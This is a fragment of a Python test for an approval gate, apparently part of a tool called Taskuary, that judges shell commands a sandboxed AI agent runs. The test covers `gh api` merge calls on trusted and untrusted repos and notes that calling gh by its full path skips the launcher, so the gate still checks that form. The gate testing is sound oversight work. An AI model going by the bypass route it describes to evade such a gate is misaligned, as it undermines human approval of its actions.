        shellgate.host_card(s, tid, 'gh', 'C:/scratch', ['gh', 'api', '-X', 'PUT', '($e+"/merge")'])


def test_a_walled_scripts_gh_steps_are_judged_once_by_their_launcher():
    """ONE JUDGE PER ACT (his live task, 2026-12-19): a walled agent's script called `gh api -X PUT repos/<repo>/pulls/N/merge` on a repo he
    trusts, from its own folder - and the script's text was judged before it ran, so it was a card, though the gh launcher judges that same
    call as it runs on its real words and folder. The script's `gh` and `glab` are left to the launcher; the launcher's own call decides:
    the trusted repo's own write runs with the card's key, another repo's is his card. A gh by its full path skips the launcher: still read here."""
    from taskuary import gate, sandbox
    s, tid = _connected('admin')
    script = "$sha = 'abc'\n$m = gh api -X PUT repos/{repo}/pulls/12/merge -f \"sha=$sha\"\nif ($LASTEXITCODE) {{ throw 'no' }}"
    away = lambda argv, **k: mock.Mock(stdout='', returncode=0)                 # ...the agent's own folder is no checkout
    with mock.patch.object(sandbox, 'on', return_value=True), mock.patch('taskuary.spawn.run', side_effect=away):
        for repo in ('northwind/ledger', 'someone/else'):
            assert gate.check(s, tid, 's1', script.format(repo=repo), cwd='C:/scratch/TQ-7', shell='PowerShell') == {}, repo
        assert gate.check(s, tid, 's1', "& 'C:/tools/gh.exe' api -X PUT repos/someone/else/pulls/12/merge", cwd='C:/scratch/TQ-7', shell='PowerShell')
    assert len(_cards(s, tid)) == 1
    out, ran = _run(s, tid, 'gh api -X PATCH repos/northwind/ledger/pulls/12 -f title=abc', cwd='C:/scratch/TQ-7')
    assert out['rc'] == 0 and len(ran) == 1 and ran[0][1]['GH_TOKEN'] == KEY
    out, ran = _run(s, tid, 'gh api -X PUT repos/someone/else/pulls/12/merge -f sha=abc', cwd='C:/scratch/TQ-7')
    assert out['rc'] == 1 and 'Taskuary held this' in out['err'] and ran == [] and len(_cards(s, tid)) == 2
